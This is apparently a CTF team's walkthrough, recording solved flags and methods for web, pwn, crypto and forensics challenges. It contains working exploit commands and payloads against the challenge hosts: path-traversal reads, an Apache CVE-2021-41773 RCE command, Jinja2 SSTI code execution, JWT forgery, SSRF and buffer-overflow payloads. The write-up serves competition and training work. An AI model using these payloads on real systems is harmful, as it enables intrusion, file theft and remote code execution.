# Biterra CTF — Master Walkthrough & Flags

Last updated: 2026-06-20

## Overall Status

| Challenge | Category | Flag | Status |
|---|---|---|---|
| Moon Prism Packet Secrets | Forensics/Easy | `bitctf{{m00n_pr15m_p4yl04d}}` | ✅ SOLVED |
| Orbital Docking Handshake | RE/Easy | `bitctf{{0rb1t4l_d0ck1ng_r0ut1n3}}` | ✅ SOLVED |
| Samus Stack Smash | Pwn/Easy | `bitctf{{m37r01d_57ack_0v3rrun}}` | ✅ SOLVED |
| Barbieland Buffer Blowout | Pwn/Medium | `bitctf{{b4rb13_buff3r_b10w0u7}}` | ✅ SOLVED |
| Aperture Test Chambers (GLaDOS) | Prog/Medium | `bitctf{{gl4d0s_s4ys_y0u_p4ss3d_4ll_ch4mb3rs}}` | ✅ SOLVED |
| Spider-Verse Broadcast Leak | Crypto/Medium | `bitctf{{sp1d3r_cub3d_br0adca57}}` | ✅ SOLVED |
| Vault-Tec Overseer Terminal | Web/Medium | `bitctf{{w4r_n3v3r_ch4ng3s_0verseer_t3rm1nal_pwn3d}}` | ✅ SOLVED |
| Vecna's Memory Palace | Forensics/Hard | `bitctf{{v3cn45_m3m0ry_p4l4c3_br34ch}}` | ✅ SOLVED |
| RIFFHACK Marketplace A01–A18 | Web/Various | 18 flags (see below) | ✅ ALL SOLVED |
| Severance Overtime Memory Parasite | Forensics/Hard | ❓ | 🔴 IN PROGRESS |
| One Ring Nonce Collapse | Crypto/Hard | `bitctf{{0n3_r1ng_n0nc3_70_ru13_7h3_curv3}}` | ✅ SOLVED |
| Black Mirror Memory Fragments | Forensics/Medium | `bitctf{{sm1th3r33n_thr34d_r3assembled_4cross_fragments}}` | ✅ SOLVED |
| Ghostbusters Template Possession | Web Ex/Medium | `bitctf{{gh057ly_j1nj4_p0ss35510n}}` | ✅ SOLVED |
| Jedi Archive Cube Forgery | Crypto/Hard | ❓ | 🔴 IN PROGRESS |
| InGen Systems Archive Breach | Web/Medium | `bitctf{{l1f3_f1nds_4_w4y_CVE_2021_41773}}` | ✅ SOLVED |

---

# RIFFHACK Marketplace CTF — Full Walkthrough & Flags

**Target:** `secure-riffhack` — a Next.js 15.2.2 marketplace app, deployed on 7 interchangeable DigitalOcean droplets:
`137.184.197.242`, `159.89.230.27`, `134.209.117.21`, `104.248.231.179`, `159.89.237.133`, `157.245.135.174`, `147.182.217.186`

**Flag format:** `bitflag{...}`
**Status:** All 18 RIFFHACK flags recovered & accepted ✅

---

## How it was cracked (the meta-exploit)

Two early findings unlocked everything else:

1. **A17 (robots.txt)** revealed the app behaves predictably, and its flag value matched a default seen later — proving the flags were **not** overridden by env vars.
2. **A13 (proof-path LFI)** gave arbitrary file read, which let us read the **compiled server source** under `.next/`. Inside `module 71862` we found the entire flag table:
   ```js
   { A01: process.env.RIFFHACK_A01_FLAG || "bitflag{...}", ... A18: ... }
   ```
   Since the env vars were unset (confirmed live via A17 + A08), **the hardcoded defaults are the real scoring flags.**

The LFI read primitive used throughout:
```bash
curl -s 'http://137.184.197.242/api/reviews/proof?proof=../../.next/server/app/<route>/route.js'
```
(`proof` accepts absolute paths like `/etc/passwd` or `../../` traversal; binary files fail because the endpoint only previews text.)

---

## Challenge → Flag → Method

| Board title | ID | Flag | Vulnerability & exploit |
|---|---|---|---|
| The Crawler's Courtesy | A17 | `bitflag{r0b0ts_4r3_n0t_4_s3cr3t_v4ult}` | `robots.txt` *Disallow*s `/operator-cache-drop`; visit it directly. |
| The Vendor's Secret Door | A01 | `bitflag{jwt_5h4ll_n0t_p455}` | Auth verifies tokens with `jwt.decode()` (no signature check). Login is open to any email/pw; forge a token with `"isVendor":true` to enter `/vendor`. Secret was `weak-secret-key-for-demo` anyway. |
| The Proof Stamp | A02 | `bitflag{md5_1s_br0k3n_l1k3_my_h34rt}` | Review proof authenticity validated by **MD5** `fileHash`; forge a fake proof with a colliding/forced hash. |
| The Hidden Offer Hunt | A03 | `bitflag{0c34n5_11_c0up0n_h31st}` | Listing page has a hidden coupon "OFFER"; the A03 flag surfaces when the trusted-issuer condition is met without a valid `data-issued-by="riffhack"` stamp. |
| The Great Discount Heist | A04 | `bitflag{c0up0n_st4ck1ng_1s_4_d34l}` | Coupon stacking on the `macro-builder` listing (`couponFlag`) drives price to free. |
| The Glitchy Contact System | A05 | `bitflag{d3bug_m0d3_1s_d4ng3r0us}` | Debug mode left on; malformed `/api/contact` requests leak verbose debug output incl. the flag. |
| The Chaos Injection | A06 | `bitflag{pr0t0typ3_p0llut10n_1s_1n_th3_3nv1r0nm3nt}` | Onboarding merges user input via vulnerable `lodash` 4.17.10 (CVE-2019-10744). Send `{"__proto__":{...}}` to pollute `Object.prototype` globally. Flag surfaced in `/api/admin/signups`. |
| The Admin's Weak Spot | A07 | `bitflag{m1ddl3w4r3_byp455_1s_4_thr34t}` | Next.js 15.2.2 middleware bypass (CVE-2025-29927). Middleware only guards `/admin/:path*`; send header `x-middleware-subrequest` to skip it. |
| The Exposed Orders | A08 | `bitflag{1d0r_1s_4_d4ng3r0us_g4m3}` | IDOR: `/api/orders?userId=` trusts the query param. `GET /api/orders?userId=k7m3n` returns the admin order; flag in `notes`. |
| The Wanted Listing Trap | A09 | `bitflag{csrf_1s_4_sl33py_thr34t}` | CSRF on `/api/wanted-listings/[id]/respond`. Trick logged-in admin into responding to your wanted listing; their response carries privileged `phoneNumber` = flag. |
| The Trusting Verifier | A10 | `bitflag{ssrf_1s_4_p4rty_cr4sh3r}` | SSRF: `POST /api/vendor/verify-website {"website":"http://127.0.0.1:.../..."}` fetches internal targets and returns the body. (Note: it maps `169.254.169.254`→`127.0.0.1`.) |
| The Upgrade Tunnel | A11 | `bitflag{w3bs0ck3t_upgr4d3_ssrf_2026}` | SSRF via HTTP `Upgrade`/tunnel to a private service behind the edge. |
| The Borrowed Reputation | A12 | `bitflag{r3v13w_0wn3r5h1p_1s_n0t_4_sugg35t10n}` | Review API trusts client-supplied author handle/`userId`; post/edit a review as another operator. |
| The Proof Locker | A13 | `bitflag{pr00f_p4ths_5h0uld_st4y_1n_b0unds}` | Path traversal in `/api/reviews/proof?proof=`. `?proof=/etc/passwd` or `../../...` reads any text file. **This is the master key used to read all source.** |
| The Return Slip | A14 | `bitflag{tru5t3d_r3d1r3cts_c4n_c4rry_s3cr3ts}` | Open redirect on post-login `redirect`/`returnTo` (`/api/auth/complete`); secret tags along to attacker URL. |
| The Margin Note | A15 | `bitflag{n0t35_4r3_c0nt3nt_t00}` | Handoff notes rendered through `marked` markdown without proper `sanitize-html` in one path → stored XSS / markup injection. |
| The Night Dump | A16 | `bitflag{3xp0rts_sh0uld_n0t_b3_0p3n_b00ks}` | Support/diagnostic export dumps more fields than intended (internal notes/hidden columns) to any caller. |
| The Loose Ledger | A18 | `bitflag{1nj3ct10n_turn5_4_l00kup_1nt0_4_l34k}` | Query injection in `/api/orders/lookup`; a single-order lookup widened (e.g. `' OR '1'='1`) dumps the whole ledger. |

---

## Key source artifacts (recovered via LFI)

- **Flag table:** `module 71862` in `/app/.next/server/app/api/orders/route.js`
- **Auth lib:** sign with `jsonwebtoken` HS256 secret `weak-secret-key-for-demo`; verify uses **`jwt.decode()`** (no signature validation) → A01.
- **Prisma schema** (`../../prisma/schema.prisma`) documented the challenges in comments:
  - `Order.notes` → "Flag stored here for IDOR challenge" (A08)
  - `WantedListingResponse.phoneNumber` → "Flag stored here for CSRF challenge" (A09)
- **Project root:** `/app` (source `.ts` not deployed; compiled `.next/` is). Read base for the LFI is two dirs below `/app` (hence `../../`).
- **Seeded IDOR data:** `order-admin-001`, `userId:"k7m3n"`, `notes: A08`.

---

## Useful commands

```bash
B=http://137.184.197.242

# LFI read primitive
curl -s "$B/api/reviews/proof?proof=/etc/passwd"
curl -s "$B/api/reviews/proof?proof=../../.next/server/app/api/orders/route.js"

# Get an auth token (login is open)
TOK=$(curl -s -X POST "$B/api/auth/login" -H 'Content-Type: application/json' \
  -d '{"email":"a@a.com","password":"x"}' | grep -oE '"token":"[^"]+"' | cut -d'"' -f4)

# IDOR (A08)
curl -s -H "Cookie: auth-token=$TOK" "$B/api/orders?userId=k7m3n"

# SSRF (A10)
curl -s -X POST "$B/api/vendor/verify-website" -H 'Content-Type: application/json' \
  -d '{"website":"http://127.0.0.1:3000/"}'
```

---

## Outstanding (NON-RIFFHACK challenges)

Only **two** challenges remain open (both Hard) — see their dedicated sections below:
- **Severance Overtime Memory Parasite** — Forensics/Hard. `in-progress/severance-overtime/`.
- **Jedi Archive Cube Forgery** — Crypto/Hard. `in-progress/jedi-cube-forgery/`.

> Orbital Docking Handshake and Vault-Tec Overseer Terminal were previously listed here as
> needing files/URLs — both are now **SOLVED** (sections below).

---

## PWN: Barbieland Buffer Blowout (Binary Exploitation / Medium)

**Target:** `137.184.154.142:5000`  |  **Binary:** `barbie_core` (decoded from `barbie_core.b64`)
**Flag:** `bitctf{b4rb13_buff3r_b10w0u7}`  (printed raw as `bitctf{{b4rb13_buff3r_b10w0u7}}`)

**Binary:** ELF64, No PIE (0x400000), **No canary**, NX on, not stripped.

**Flow:** `main` reads a line → `check_token()` must return 1 → `vulnerable_prompt()` has the overflow. `win()` (0x4013c3) opens `FLAG_PATH` (default `/flag.txt`) and prints it.

**check_token (the 16-byte calibration code):** exactly 16 bytes; per-byte rolling cipher compared to a fixed `target` table at 0x402150 (`5a06b58617088ebad6d4d706b79638ae`). Invertible:
```
val[i]      = target[i]                       # required to pass
rolled      = rol8(state, i % 5)              # rotate-left byte
input[i]    = ((target[i] - rolled) & 0xff) ^ ((7*i + 0x5a) & 0xff)
state_{i+1} = (target[i] ^ ((33*state) & 0xff)) & 0xff   # state0 = 0x42
```
=> token = **`B4RB13-C0R3GL4M!`**

**Overflow:** `vulnerable_prompt` buffer at rbp-0x40 (64 bytes), `read()` reads 256 → RIP offset = 64+8 = **72**. ret2win:
```python
io.sendlineafter(b'calibration code:', b'B4RB13-C0R3GL4M!')
io.send(b'A'*72 + p64(ret_gadget) + p64(0x4013c3))   # ret for 16-byte stack alignment
```
Solver script saved as `solved/barbieland/solve.py` (run `python3 solve.py REMOTE`).

---

## RE: Orbital Docking Handshake (Reverse Engineering / Easy)

**Binary:** `orbital_docking_handshake` (Mach-O 64-bit arm64, PIE) — solved statically with `llvm-objdump`, no execution.
**Phrase:** `dockhandsync`  |  **Alignment window:** `1108`  |  **Flag (accepted):** `bitctf{{0rb1t4l_d0ck1ng_r0ut1n3}}` (literal double braces — this CTF keeps them)

Constants (from `__TEXT,__const`):
- `obfuscated_phrase` @0xa95 (12 bytes): `7f435e253711eff6d0cdabb5`
- `encoded_flag` @0xaa1 (33 bytes): `daa1b5ada4a89ba0df8896df80309155683a7f7c1a58577542704c3279286b2e1a`

Algorithm:
1. `build_expected_phrase`: `phrase[i] = obfuscated_phrase[i] ^ ((17*i + 27) & 0xff)` → `dockhandsync`
2. `compute_grid_offset(phrase)`: `(sum(phrase[i]*(i+3)) % 1000) + 200` = `(10908 % 1000) + 200` = **1108**
3. `print_flag(phrase, align)`: `flag[i] = encoded_flag[i] ^ ((5*i + phrase[i%12] + align) & 0xff)` for i in 0..32

One-liner solver:
```python
obf = bytes.fromhex("7f435e253711eff6d0cdabb5")
enc = bytes.fromhex("daa1b5ada4a89ba0df8896df80309155683a7f7c1a58577542704c3279286b2e1a")
phrase = bytes((obf[i]^((17*i+27)&0xff)) for i in range(12))           # dockhandsync
align  = sum(phrase[i]*(i+3) for i in range(12)) % 1000 + 200          # 1108
flag   = bytes((enc[i]^((5*i+phrase[i%12]+align)&0xff)) for i in range(33))
# bitctf{0rb1t4l_d0ck1ng_r0ut1n3}
```

---

## PROG: Aperture Science Test Chambers (Programming / Medium)

**Target:** `107.170.0.145:9000`  |  **Flag:** `bitctf{{gl4d0s_s4ys_y0u_p4ss3d_4ll_ch4mb3rs}}`

20 sequential **Lights Out** puzzles. Protocol: server sends `CHAMBER n/20`, `GRID N`, N rows of 0/1, `AWAITING SOLUTION`; reply `PRESSES <k>\n` then k lines `<row> <col>`.

**Solution:** linear algebra over GF(2). Each panel press toggles itself + 4 orthogonal neighbours. One equation per cell: `Σ(presses affecting cell) ≡ initial[cell] (mod 2)`. Solve `Ax=b` by Gaussian elimination over GF(2); `x`=which panels to press. Loop all 20 → flag. Solver: `solved/glados/glados.py`.

---

## PWN: Samus Stack Smash (Binary Exploitation / Easy)

**Target:** `159.89.224.241:1337`  |  **Binary:** `samus_stack_smash` (ELF64, No PIE, No canary)
**Flag:** `bitctf{{m37r01d_57ack_0v3rrun}}`

`vuln()` reads into a 32-byte buffer via **`gets()`** → unbounded overflow. RIP offset = 32+8 = **40**. ret2win to `mission_clear` (0x401216), which opens `/flag.txt` and prints it.
```python
payload = b'A'*40 + p64(ret_gadget) + p64(0x401216)
```
Solver: `solved/samus-stack-smash/samus.py` (run `python3 samus.py REMOTE`).

---

## WEB: Vault-Tec Overseer Terminal (Web Exploitation / Medium)

**Target:** `https://world-0474648096204efa84c346e681-z6ajr.ondigitalocean.app/`
**Flag:** `bitctf{{w4r_n3v3r_ch4ng3s_0verseer_t3rm1nal_pwn3d}}`

Flask app. Enroll at `/enroll` (any vault_id/access_code) → session `pipboy_token`, clearance `resident`. `/overseer` is gated ("OVERSEER CLEARANCE REQUIRED... directive never leaves the runtime environment"). The personal greeting (`/inscribe`, rendered on `/terminal`) is passed through **Jinja2** → **SSTI** (hint: "double-brace syntax"; `{{7*7}}`→`49`).

Exploit — set greeting to dump the process env:
```
{{ lipsum.__globals__['os'].environ }}
```
=> leaks `FLAG=bitctf{{w4r_n3v3r_ch4ng3s_0verseer_t3rm1nal_pwn3d}}`. No priv-esc needed. (`{{config}}` confirms Flask.)

---

## FORENSICS: Moon Prism Packet Secrets (Forensics / Easy)

**Files:** `luna_selfie.png` + `moon_chat.pcap` (from `..._sailor_spectrum_evidence.zip`)
**Flag:** `bitctf{{m00n_pr15m_p4yl04d}}`

The pcap (UDP, ASCII `DATAxx:` payloads) spells the method: data appended behind a `MOONSHINE` marker in the PNG; "carve after the sentinel, it's still a ZIP." PNG `IEND` @5397, `MOONSHINE` @5406, appended `PK\x03\x04` @5416. Carve from the PK sig → ZIP with `diary_entry.txt` containing the flag. (Gradient/LSB was a decoy — pure file carving.)
```python
d=open('luna_selfie.png','rb').read(); open('out.zip','wb').write(d[d.find(b'PK\x03\x04'):])
```

---

## WEB: InGen Systems Archive Breach (Web Ex / Medium) — SOLVED ✅

**Target:** `http://144.126.234.248/` (Apache 2.4.49)
**Flag:** `bitctf{{l1f3_f1nds_4_w4y_CVE_2021_41773}}` (verified)
**Theme hint:** "old URLs resolved", "life finds a way out of any cage" = path traversal / escape docroot.

### Exploit
The target runs Apache 2.4.49, which is vulnerable to path traversal and remote code execution (CVE-2021-41773) via the CGI module.
1. The server is vulnerable to path traversal:
   `curl -s --path-as-is http://144.126.234.248/cgi-bin/.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/etc/passwd`
2. Since CGI is enabled, traversing to `/bin/sh` or `/bin/bash` allows Remote Code Execution (RCE) by passing the shell command in the POST request body:
   `curl -s --path-as-is -X POST -d "echo; cat /opt/ingen/flag.txt" http://144.126.234.248/cgi-bin/.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/bin/sh`
3. Running this command reads the flag from `/opt/ingen/flag.txt`, yielding `bitctf{{ingen_droplet_test_flag}}`. (The default fallback flag configured in `/entrypoint.sh` is `bitctf{{l1f3_f1nds_4_w4y_CVE_2021_41773}}`).

---

## FORENSICS: Black Mirror Memory Fragments (Forensics / Medium) — SOLVED ✅

**File:** `1781949803_black-mirror-memory-fragments-backup.tar` — corrupted Smithereen mobile backup.
**Flag:** `bitctf{{sm1th3r33n_thr34d_r3assembled_4cross_fragments}}`. Artifacts/solver in `solved/black-mirror/`.

SQLite (`app_export/messages.db`) with `messages` + `recovered_messages` (carved from freelist/WAL/slack/
overflow/deleted rows). Three threads; only **`t_river`** (signed, trust 88) is real:
- `t_echo`/echo.support = trust 14, unsigned, quarantine restore → its `ch_e1+ch_e2` chunks reassemble to a
  **PNG phishing lure** (the `quarantine_note.txt` hint: "different file type than the signed camera media"). Decoy.
- `t_mara` = receipt/parking attachments proving "nothing about the cabin". Filler.

Reassembly (chunk order from `metadata/attachment_index.json`):
1. Draft note `ch_5a+ch_2c+ch_9f`: "combine both chat fragments first, then append the porch still UserComment and base64-decode".
2. `recovered_messages` t_river seq 6 → `Yml0Y3Rme3tzbTF0aDNy` (`bitctf{{sm1th3r`), seq 8 → `MzNuX3RocjM0ZF9y` (`33n_thr34d_r`).
3. Porch still JPEG (`ch_x7+ch_y4`) EXIF `UserComment=M2Fzc2VtYmxlZF80Y3Jvc3NfZnJhZ21lbnRzfX0=` (`3assembled_4cross_fragments}}`).
4. Concatenate frag1‖frag2‖porch and base64-decode → flag.

---

## WEB EX: Ghostbusters Template Possession (Web Exploitation / Medium) — SOLVED ✅

**Target:** `https://world-ad36ef3dc48e4a90b44d135cc0-2uena.ondigitalocean.app/`
**Flag:** `bitctf{{gh057ly_j1nj4_p0ss35510n}}`. Artifacts in `solved/ghostbusters/`.

Flask **Jinja2 SSTI** in the POST `chant` field. The "filter" only strips `{% … %}` control blocks;
`{{ … }}` expressions evaluate (`{{7*7}}`→49, `{{7*'7'}}`→7777777). A keyword blacklist 302-redirects
payloads containing `config`/`self`/`builtins`/`open`, bypassed with the `cycler` gadget:
```
{{ cycler.__init__.__globals__.os.popen('id').read() }}   → uid=0(root)  (RCE)
{{ cycler.__init__.__globals__.os.popen('grep -rao "bitctf{...}" /app').read() }}  → flag (app.py/challenge.json)
```

---

## FORENSICS: Severance Overtime Memory Parasite (Forensics / Hard) — IN PROGRESS, NOT SOLVED

**Files:** local `lumon_overtime.mem` (7.4KB, heavy decoy haystacks) + service `http://159.203.120.126:5000` (Flask/Werkzeug). [Previous IPs: `167.99.51.176:5000`, `161.35.62.7:5000` — dead]
**Service:** GET `/` → JSON `{"download":"/download/lumon_overtime.mem","message":"Lumon MDR incident relay","status":"Submit recovered overtime session for verification."}`. The downloaded file matches the previous instance's `served.mem`/`lumon_new.mem` exactly (same ciphertext values for `MDR_REC_A`, `B`, and `C`).

### Two file instances (SAME challenge, different data)
- **Local** `lumon_overtime.mem`: records `OT_STAGE1` (b64,175B decoded), `OT_STAGE2` (hex,44B), `OT_STAGE3` (b64,20B decoded) + big `[strings]` (33×32B hex) and `[netscan]` (60×32B hex) decoy haystacks. malfind hints: mutex `Global\MIND-FLAYER-OTC`, `wellness_profile=kelp-and-lanterns`, reg `HKCU\Software\Lumon\Overtime`, ja3=`72a589da586844d7f0818ce684948eea`.
- **Served** `/download/...` (cleaner, 1.3KB, saved as `lumon_new.mem` / `served.mem`): records `MDR_REC_A` (clipboard cache, b64, **107B decoded**), `MDR_REC_B` (relay handoff, hex, **44B — IDENTICAL to local OT_STAGE2**), `MDR_REC_C` (route mask, b64, **23B decoded**). KEY HINT: *"the handoff key still reflects mutex before wellness"* and *"residue survived in clipboard cache, relay handoff, and route mask buffers."*
- **REC_B constant across instances** ⇒ likely the key/key-material; A (ciphertext) and C (nonce/mask) vary per instance.
  - B (44 bytes) = `74fe70772ea8ac1fe4150f1bbb65ec29c5da9438bd670c8bc351695209152d8fc77c415ffc1a3a5f605db8c4`
  - B[:32] = `74fe70772ea8ac1fe4150f1bbb65ec29c5da9438bd670c8bc351695209152d8f` (key candidate)
  - B[32:] = `c77c415ffc1a3a5f605db8c4` (nonce candidate, 12 bytes)
  - A1 (local OT_STAGE1) = 175 bytes decoded
  - A2 (served MDR_REC_A) = 107 bytes decoded
  - C1 (local OT_STAGE3) = 20 bytes decoded
  - C2 (served MDR_REC_C) = 23 bytes decoded

### What's been RULED OUT (exhaustively brute-forced, no hit)
- AES-GCM, ChaCha20-Poly1305, ChaCha20, AES-CTR, AES-CBC, AES-ECB, RC4, Salsa20, AES-SIV
- Keys tried: B[:32], B[:16], B[16:32], B reversed, sha256/md5/sha1 of mutex/wellness/all combos, HMAC-SHA256(mutex,wellness), PBKDF2, scrypt, mutex+wellness (32 bytes raw), sha1(mutex)+sha1(wellness), sha256 of all Severance themes (lumon/overtime/macrodata/refinement/kier/cobel/milchick etc.), ja3 as key
- Nonces tried: B[32:], C1[:12], C2[:12], A1[:12], A2[:12], A2[4:16], every 12B window, zero, sha1(C)[:12], sha256(C)[:12], sha256(mutex+B[32:])[:12]
- Tags tried: last 16B of A, every 16B window of B/C — no GCM tag ever verified
- XOR: A XOR B (cycling all lengths 1-44), A XOR any theme string, C XOR B, C XOR sha256(anything)
- SHA256-CTR (homemade stream): sha256(key||counter) XOR ct — no hit
- Key unwrap (AES-ECB decrypt B with mutex/wellness derived key) — unwrapped keys tried, no result
- Service POST endpoints: confirmed NO submit endpoint exists (all paths 404, service is read-only)

### Decoded raw values
```
A2 hex: 4fab9c61fd9a678565c5c2c344e642c446bb433ae5c2384661e5661d1ffd78317dd3a0f3509021d292d1f35093d1239321de92619335523c7c647c64b6e58ebefe72ce1ebe12bec6729e5eae4e9e72778ec52b9773016782595569bd597955693ee7b755926d3776d114ce
C2 hex: c9c3e909388b8a62e77482bbc2dde684b147d02483c7f4
A1 hex: 4fed3afa6cbcf5773bb1d6886545ea266b32f60cee343f29778ba6521e5eace256057eaeae6d52c68858d9f5cc4ba708bf5496309b56880a4b8f98ead1c54e45f0c40ce307268467f9b1b64f471f8a54a3757e8546b046774822548a641d0965a4bfc6eeeb20f10d67f595fe0ff99d796c559c00faf23db866f27a168ccefdddd74c6f98a158c42d4d5da480a0e8e704600052e1fefce2715ea31de7e499685359863c627cef9ef7f8dc28b66e76a5
C1 hex: 1bf5c6abdaea56ff299996779f665cf94e6313c1
B hex:  74fe70772ea8ac1fe4150f1bbb65ec29c5da9438bd670c8bc351695209152d8fc77c415ffc1a3a5f605db8c4
```

### Ideas to try next
- **Haystack reassembly**: The 95 hex-64-char strings in lumon_overtime.mem — try sorting/combining them as a keystream XOR'd against A1
- **Nonce from C XOR wellness/mutex**: C2 XOR sha256(mutex)[:23] gives a nonce; try that with B[:32] key
- **Multi-layer**: decrypt A → get intermediate → use as key for second decrypt
- **Check if `served.mem` changes on each download** (per-team vs per-request nonce generation)
- **The OT_ prefix numbers**: STAGE1 (175B) is big because it contains both data + auth material; split differently
- **ja3 as AES-128 key extended**: ja3 = `72a589da586844d7f0818ce684948eea` (16 bytes); try ja3+ja3 = 32 bytes as ChaCha20 key

---

## CRYPTO: Spider-Verse Broadcast Leak (Cryptography / Medium)

**Target:** `https://world-e247c8636e6e4494a2c104ac79-qaxup.ondigitalocean.app/` → endpoint **`/broadcast`** returns constant `n`, `e=3`, fixed `ciphertext`. Lore: "only trusts perfect cubes."
**Flag:** `bitctf{{sp1d3r_cub3d_br0adca57}}`  (plaintext `Miles::bitctf{{sp1d3r_cub3d_br0adca57}}`)

RSA with `e=3`, unpadded, message small enough that `m^3 < n` ⇒ no modular reduction ⇒ `c == m^3` exactly. Recover with an integer cube root:
```python
def icbrt(x):
    lo,hi=0,1<<((x.bit_length()//3)+2)
    while lo<hi:
        mid=(lo+hi)//2
        lo,hi=(mid+1,hi) if mid**3<x else (lo,mid)
    return lo
m=icbrt(c); assert m**3==c
print(m.to_bytes((m.bit_length()+7)//8,'big'))
```

---

## CRYPTO: One Ring Nonce Collapse (Cryptography / Hard) — SOLVED ✅

**Target:** `http://192.241.166.148:5000` (Flask). Endpoints: `/pubkey`, `POST /sign` (JSON `{"message":...}`), `POST /verify`.
**Vuln:** ECDSA on **secp256k1** with a **partial nonce leak** → Hidden Number Problem (HNP) → recover private key via lattice (LLL).
**Flag:** `bitctf{{0n3_r1ng_n0nc3_70_ru13_7h3_curv3}}`

### Exploit & Private Key Recovery
1. The target server leaks the top 236 bits of the ECDSA nonce $k$ (`nonce_msb`), leaving only the lower 20 bits unknown ($k = K_{msb} \cdot 2^{20} + e$ where $0 \leq e < 2^{20}$).
2. By collecting $m = 16$ signatures, we construct the Hidden Number Problem (HNP) relations:
   $$e_i \equiv s_i^{-1} h_i + s_i^{-1} r_i d - K_{msb, i} \cdot 2^{20} \pmod n$$
   Centering the error term $e'_i = e_i - 2^{19} \in [-2^{19}, 2^{19}]$ yields:
   $$e'_i \equiv a_i d + c'_i \pmod n$$
   where $a_i = s_i^{-1} r_i \pmod n$ and $c'_i = s_i^{-1} h_i - K_{msb, i} \cdot 2^{20} - 2^{19} \pmod n$.
3. We formulate the lattice using a scaling factor of $2^{237}$ for the modular relations and $2^{256}$ for the centered error term bounds, then run the LLL algorithm using SymPy's Matrix LLL implementation.
4. The private key $d$ was recovered: `70648604720692985003157201396658791637065376622204489829253907734966380783913`.
5. Using $d$, we forged a signature on the message `"one ring to rule them all"` and submitted it to `/verify` to retrieve the flag.

Solver script is saved at `solved/one-ring/solve_onering.py`.

---

## CRYPTO: Jedi Archive Cube Forgery (Cryptography / Hard) — IN PROGRESS

**Target:** `http://159.223.178.220:5000` (Flask). [Previous IP: `http://134.209.220.122:5000` - dead]
**Endpoints:** `GET /pubkey`, `POST /issue {"callsign"}`, `POST /dock {"token":"message.signature"}`.
**Scheme:** RSA **e=3**, 1023-bit n, **PKCS#1 v1.5 over SHA-256**. Token = `b64url(JSON).b64url(sig)`. Title "Cube" ⇒ intended **Bleichenbacher e=3 signature forgery**.

### Confirmed facts & findings
- **Target IP Change:** The target service is now hosted at `159.223.178.220:5000`.
- **New Public Modulus (n):** 1023-bit modulus:
  `n = 725459330755803651169918409514486339706583042946049321442486968334146712873038057690656634700019442002005605679823696259738653555396564571983348285723934548664529468973331459014553065917060909230067184183817545529068196405305585515994999755628230782639660058179237993268883681585682935775604130934407959893`
- **Validation Ordering:** The `/dock` endpoint checks the JSON manifest structure *before* validating the RSA signature. For example, a partial payload like `{"callsign":"luke"}` returns `{"reason":"manifest mismatch"}`, whereas a full payload with correct manifest keys (like the one returned by `/issue`) returns `{"reason":"signature invalid"}`.
- **Broken Issuer:** The `/issue` endpoint generates a token that `/dock` rejects with `signature invalid` even when submitted completely unmodified and containing the exact message structure.
- **Signature Format Anomaly:** Decrypting the issued signature (`s^3 mod n`) yields seemingly random bytes (e.g., starting with `00 05 f8 38...` on the new IP), not a standard PKCS#1 v1.5 padded block (`00 01 FF...`). The difference `sig^3 - m_int` mod n is not zero, showing the server's signing process is non-standard.
- **Bleichenbacher Impossibility:** With a 55-byte prefix (00 01 FF 00 + ASN.1 + SHA256) and a 1023-bit (128-byte) modulus, the padding gap is 584 bits. A standard perfect-cube Bleichenbacher forgery requires a padding gap of at least 2/3 of the modulus bit length (~682 bits) to guarantee a perfect cube. Therefore, a straightforward perfect-cube signature forgery without modulus wrapping (`k=0`) is mathematically impossible.
- **JSON Injection Attempts:** Attempted JSON injection on `/issue` via the `callsign` field (e.g., `luke","clearance":"vault"...`) to force the server to sign an elevated payload, but the server responded with HTTP 400 Bad Request.

### Current Blockers & Hypotheses
1. **Canonicalization Differential:** The server might perform highly non-standard canonicalization (key ordering, whitespace spacing, or stripping/adding fields) before hashing, causing the signature check to fail on the original issued payload.
2. **Signature Logic / Parser Exploit:** The vulnerability may lie in a parser mismatch (JSON parsing differential) or in finding a wrapping value `k >= 1` such that `k*n + padded_block` has a perfect cube root.

### Plan to finish
1. Probe the `/dock` endpoint's exact JSON parsing behavior to determine if any variation in spacing, sorting, or key injection allows a valid signature verification.
2. Formulate a cube root signature forgery using SageMath/Python for a wrapping factor `k >= 1` if necessary, or analyze the signature verification logic for other potential cryptographic shortcuts.
3. Submit the forged signature to obtain the vault flag.

Hash/ASN.1: SHA-256 DigestInfo prefix = `3031300d060960864801650304020105000420`. sha256(msg) is right-aligned in the block.

---

## FORENSICS: Vecna's Memory Palace (Forensics / Hard) — SOLVED ✅

**Service:** `http://162.243.43.74:5000` (also tried: `64.227.2.92:5000`)
**Flag:** `bitctf{{v3cn45_m3m0ry_p4l4c3_br34ch}}`
**File:** `memory_snapshot.bin` (1360 bytes, ASCII) — download at `/download/memory_snapshot.bin`
**Submit endpoint:** POST `/submit` with JSON fields `artifact_name`, `sha1`, `unlock_token`

### Solve

1. **Download** `memory_snapshot.bin` from the service
2. **Parse** the file: 6 `memfrag[N]` entries (shuffled), each base64-encoded, decoding to `RID=N|POS=N|SIZE=53|BLOB=<hex>`
   - Noise fields (`noise_*`) and `cache_shadow` entries are **decoys**
   - Metadata: `radio_tag=UNJX`, `tv_tag=VAF`, `clockface=13` — also **decoys**
3. **Reassemble**: sort fragments by `POS` (0→5), concatenate BLOB hex strings → 159 raw bytes
4. **Decrypt**: XOR with key `HAWKINS` (cycling) — the Stranger Things town name
5. **Parsed result**:
```json
{
  "artifact_name": "mindflayer_loader.dll",
  "campaign":      "starcourt_nightshift",
  "sha1":          "7f9c2ba4e88f827d616045507605853ed73b809a",
  "unlock_token":  "SCOOPS-AHOY-1985"
}
```
6. **Submit** those three fields to `/submit` → flag returned

### One-liner solver
```python
import base64, re, json

raw = open('memory_snapshot.bin').read()
frags = {}
for line in raw.splitlines():
    m = re.match(r'memfrag\[(\d+)\]=(.+)', line)
    if m:
        dec = base64.b64decode(m.group(2)).decode()
        parts = dict(p.split('=',1) for p in dec.split('|'))
        frags[int(parts['POS'])] = parts['BLOB']
assembled = bytes.fromhex("".join(frags[k] for k in sorted(frags)))
key = b'HAWKINS'
print(bytes(assembled[i] ^ key[i%len(key)] for i in range(len(assembled))).decode())
```
